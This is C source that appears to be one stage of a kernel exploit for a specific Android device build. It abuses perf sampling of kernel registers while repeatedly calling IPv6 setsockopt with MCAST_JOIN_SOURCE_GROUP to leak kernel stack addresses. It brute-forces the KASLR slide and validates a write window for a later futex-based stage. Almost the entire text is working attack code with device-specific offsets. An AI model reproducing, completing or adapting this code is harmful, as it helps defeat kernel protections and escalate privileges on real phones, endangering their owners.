#define REG_SP 31

/* do_ipv6_setsockopt in this build (kernel/vmlinux_y7s_A11.sym); the next
 * symbol is compat_ipv6_setsockopt, so the body spans 0x13F8 bytes. */
#define Y7S_DO_IPV6_SETSOCK_STATIC 0xffffff800906871cULL
#define Y7S_DO_IPV6_SETSOCK_SPAN   0x13F8ULL
#define Y7S_KASLR_MAX              0x40000000ULL
#define Y7S_KASLR_STEP             0x200000ULL
#define SP_MAX                     1024
#define SP_ROUND_ITERS             120000
#define SP_ROUNDS                  40

/* ------------------------------------------------------------------ */
/* [0]+[2] SLIDE + WINDOW, measured together                           */
/*                                                                     */
/* The thread hammers the exact stamping call (MCAST_JOIN_SOURCE_GROUP */
/* with family 0 -> -EADDRNOTAVAIL) while perf samples its own kernel  */
/* stack.  For the right KASLR slide, every sample that falls inside   */
/* do_ipv6_setsockopt's body shares ONE SP word (the frame is fixed),  */
/* and that SP+0x30 is the copy target W.                              */
/*                                                                     */
/* Two device facts forced the shape of this loop:                     */
/*   - the kernel stops delivering samples after ~170 per event (ring  */
/*     flow control is not honoured for this unattached sw event), so  */
/*     the event is REOPENED every SP_ROUND_ITERS calls;               */
/*   - the "min sample IP" slide estimate is unreliable (it was off by  */
/*     0x1000000 once), so the slide is calibrated against the copy    */
/*     site instead and cross-checked against the panic-pinned waiter  */
/*     distance E-0x1E0.                                               */
/*                                                                     */
/* SAFETY: runs before the futex staging; writes 264 zero bytes at W   */
/* and touches no kernel state.                                        */
/* ------------------------------------------------------------------ */
struct sp_samp {
    uint64_t ip;
    uint64_t sp;
};

static int sp_drain(const unsigned char *base, uint64_t mask, uint64_t *tail,
                    struct sp_samp *out, int *pn, int max, int *p_alien)
{
    volatile struct perf_event_mmap_page *mp =
        (volatile struct perf_event_mmap_page *)(base - (size_t)sysconf(_SC_PAGESIZE));
    uint64_t head;
    size_t pgsz = (size_t)sysconf(_SC_PAGESIZE);
    uint32_t self_tid = (uint32_t)syscall(SYS_gettid);
    uint32_t self_pid = (uint32_t)getpid();
    int n = *pn;

    __sync_synchronize();
    head = mp->data_head;
    __sync_synchronize();
    while (*tail != head && n < max) {
        uint64_t off = *tail & mask;
        unsigned char rec[64];
        size_t first = 2 * pgsz - (size_t)off;
        struct { uint32_t type; uint16_t misc; uint16_t size; } h;
        if (first > sizeof(rec)) first = sizeof(rec);
        memcpy(rec, base + off, first);
        if (first < sizeof(rec)) {
            size_t rest = sizeof(rec) - first;
            if (rest > 2 * pgsz) rest = 2 * pgsz;
            memcpy(rec + first, base, rest);
        }
        memcpy(&h, rec, sizeof(h));
        if (h.size < 8 || h.size > 2 * pgsz) break;     /* corrupt record */
        if (h.type == PERF_RECORD_SAMPLE && h.size >= 48 && h.size <= sizeof(rec)) {
            uint64_t ip, tidw, abi, sp;
            memcpy(&ip, rec + 8, 8);
            memcpy(&tidw, rec + 16, 8);
            memcpy(&abi, rec + 24, 8);
            memcpy(&sp, rec + 32, 8);
            if ((uint32_t)(tidw & 0xFFFFFFFFu) == self_pid &&
                (uint32_t)(tidw >> 32) == self_tid && abi == 2 &&
                sp >= 0xFFFFFF8000000000ULL) {
                out[n].ip = ip;
                out[n].sp = sp;
                n++;
            } else {
                (*p_alien)++;
            }
        }
        *tail += h.size;
    }
    mp->data_tail = *tail;
    *pn = n;
    return n;
}

static int setsp_probe(uint64_t *out_copy_sp)
{
    static struct sp_samp samp[SP_MAX];
    struct perf_event_attr a;
    unsigned char buf[G3_W_SIZE];
    int sock = -1, ns = 0, alien = 0, bad_errno = 0, round, i, rc = -1;
    size_t pgsz;
    uint64_t t0;

    pgsz = (size_t)sysconf(_SC_PAGESIZE);

    sock = socket(AF_INET6, SOCK_DGRAM, 0);
    if (sock < 0) {
        lg("[setsp] socket errno=%d\n", errno);
        return -1;
    }
    memset(buf, 0, sizeof(buf));    /* family 0 -> never walks multicast */

    memset(&a, 0, sizeof(a));
    a.size = sizeof(a);
    a.type = PERF_TYPE_SOFTWARE;
    a.config = PERF_COUNT_SW_CPU_CLOCK;
    a.sample_period = 1000000;      /* 1 ms of this thread's cpu time */
    a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_TID | PERF_SAMPLE_REGS_INTR;
    a.sample_regs_intr = (1ULL << REG_SP) | (1ULL << 32 /*PC*/);
    a.exclude_kernel = 0;
    a.watermark = 1;
    a.wakeup_watermark = 1;

    t0 = mono_ms();
    for (round = 0; round < SP_ROUNDS && ns < SP_MAX; round++) {
        int fd = -1;
        void *ring;
        unsigned char *base;
        uint64_t mask, tail = 0;

        for (i = 0; i < 3 && fd < 0; i++)
            fd = (int)perf_open_raw(&a, 0, -1, -1, 0);
        if (fd < 0) {
            lg("[setsp] perf open errno=%d (round %d)\n", errno, round);
            break;
        }
        ring = mmap(NULL, 3 * pgsz, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
        if (ring == MAP_FAILED) {
            lg("[setsp] mmap errno=%d\n", errno);
            close(fd);
            break;
        }
        base = (unsigned char *)ring + pgsz;
        mask = 2 * pgsz - 1;

        for (i = 0; i < SP_ROUND_ITERS && ns < SP_MAX; i++) {
            int j;

            errno = 0;
            j = setsockopt(sock, IPPROTO_IPV6, MCAST_JOIN_SOURCE_GROUP,
                           buf, (socklen_t)sizeof(buf));
            if (j != -1 || errno != EADDRNOTAVAIL) {
                bad_errno++;
                if (bad_errno <= 3)
                    lg("[setsp] setsockopt rc=%d errno=%d (expected -1/%d)\n",
                       j, errno, EADDRNOTAVAIL);
            }
            sp_drain(base, mask, &tail, samp, &ns, SP_MAX, &alien);
        }
        munmap(ring, 3 * pgsz);
        (void)ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
        close(fd);
        if (mono_ms() - t0 > KSP_WALL_MS) {
            lg("[setsp] wall-clock cap at round %d samples=%d\n", round, ns);
            break;
        }
    }
    if (sock >= 0) close(sock);

    if (bad_errno) {
        lg("[setsp] the kernel did not answer -EADDRNOTAVAIL -> STOP\n");
        return -1;
    }
    lg("[setsp] samples=%d (other/foreign=%d) in %llu ms\n", ns, alien,
       (unsigned long long)(mono_ms() - t0));
    if (ns < 32) {
        lg("[setsp] too few samples -> STOP\n");
        return -1;
    }

    /* --- slide calibration -------------------------------------------
     * Score every 2 MiB slide by the samples that land inside
     * do_ipv6_setsockopt and agree on one SP.  Report the runners-up so a
     * failure is diagnosable from the log alone. */
    {
        uint64_t slide, cand[3] = {0, 0, 0};
        int cn[3] = {0, 0, 0}, csp_ok[3] = {0, 0, 0};
        uint64_t csp[3] = {0, 0, 0};

        for (slide = 0; slide <= Y7S_KASLR_MAX; slide += Y7S_KASLR_STEP) {
            uint64_t lo = Y7S_DO_IPV6_SETSOCK_STATIC + slide;
            uint64_t hi = lo + Y7S_DO_IPV6_SETSOCK_SPAN;
            uint64_t one = 0;
            int cnt = 0, bad = 0, k, slot;

            for (k = 0; k < ns; k++) {
                if (samp[k].ip < lo || samp[k].ip >= hi) continue;
                if (!cnt) one = samp[k].sp;
                else if (samp[k].sp != one) bad++;
                cnt++;
            }
            if (!cnt || bad) continue;
            for (slot = 0; slot < 3; slot++) {
                if (cnt > cn[slot]) {
                    int m;
                    for (m = 2; m > slot; m--) {
                        cn[m] = cn[m - 1]; cand[m] = cand[m - 1];
                        csp[m] = csp[m - 1]; csp_ok[m] = csp_ok[m - 1];
                    }
                    cn[slot] = cnt; cand[slot] = slide; csp[slot] = one;
                    csp_ok[slot] = 1;
                    break;
                }
            }
        }
        for (i = 0; i < 3; i++) {
            if (!csp_ok[i]) continue;
            lg("[setsp] cand%d slide=%#llx hits=%d sp=%#llx in-page=%#llx\n",
               i, (unsigned long long)cand[i], cn[i],
               (unsigned long long)csp[i],
               (unsigned long long)(csp[i] & 0x3FFFULL));
        }
        if (!csp_ok[0] || cn[0] < KSP_MIN_HITS) {
            lg("[setsp] no usable slide candidate (need %d agreeing hits) "
               "-> STOP, nothing written\n", KSP_MIN_HITS);
            return -1;
        }
        *out_copy_sp = csp[0];
        g_slide = cand[0];
        lg("[setsp] slide=%#llx copy_sp=%#llx hits=%d\n",
           (unsigned long long)g_slide, (unsigned long long)csp[0], cn[0]);
    }

    /* --- prove the layout against the panic-pinned waiter ------------- */
    {
        uint64_t w = *out_copy_sp + 0x30ULL;
        uint64_t e = (*out_copy_sp & ~0x3FFFULL) + G3_E_INPAGE;
        uint64_t delta = (e - 0x1E0ULL) - w;

        lg("[setsp] E=%#llx W=%#llx waiter(E-0x1e0)=%#llx delta=%#llx "
           "table=%#llx\n",
           (unsigned long long)e, (unsigned long long)w,
           (unsigned long long)(e - 0x1E0ULL), (unsigned long long)delta,
           (unsigned long long)G3_WAITER_OFF);
        if (delta != (uint64_t)G3_WAITER_OFF) {
            lg("[setsp] GREQS_TO_RT_BASE MISMATCH -> re-derive the slot table; "
               "nothing was written\n");
            return -1;
        }
        if (w + G3_W_SIZE > e) {
            lg("[setsp] window would reach past E -> STOP\n");
            return -1;
        }
    }
    rc = 0;
    return rc;
}
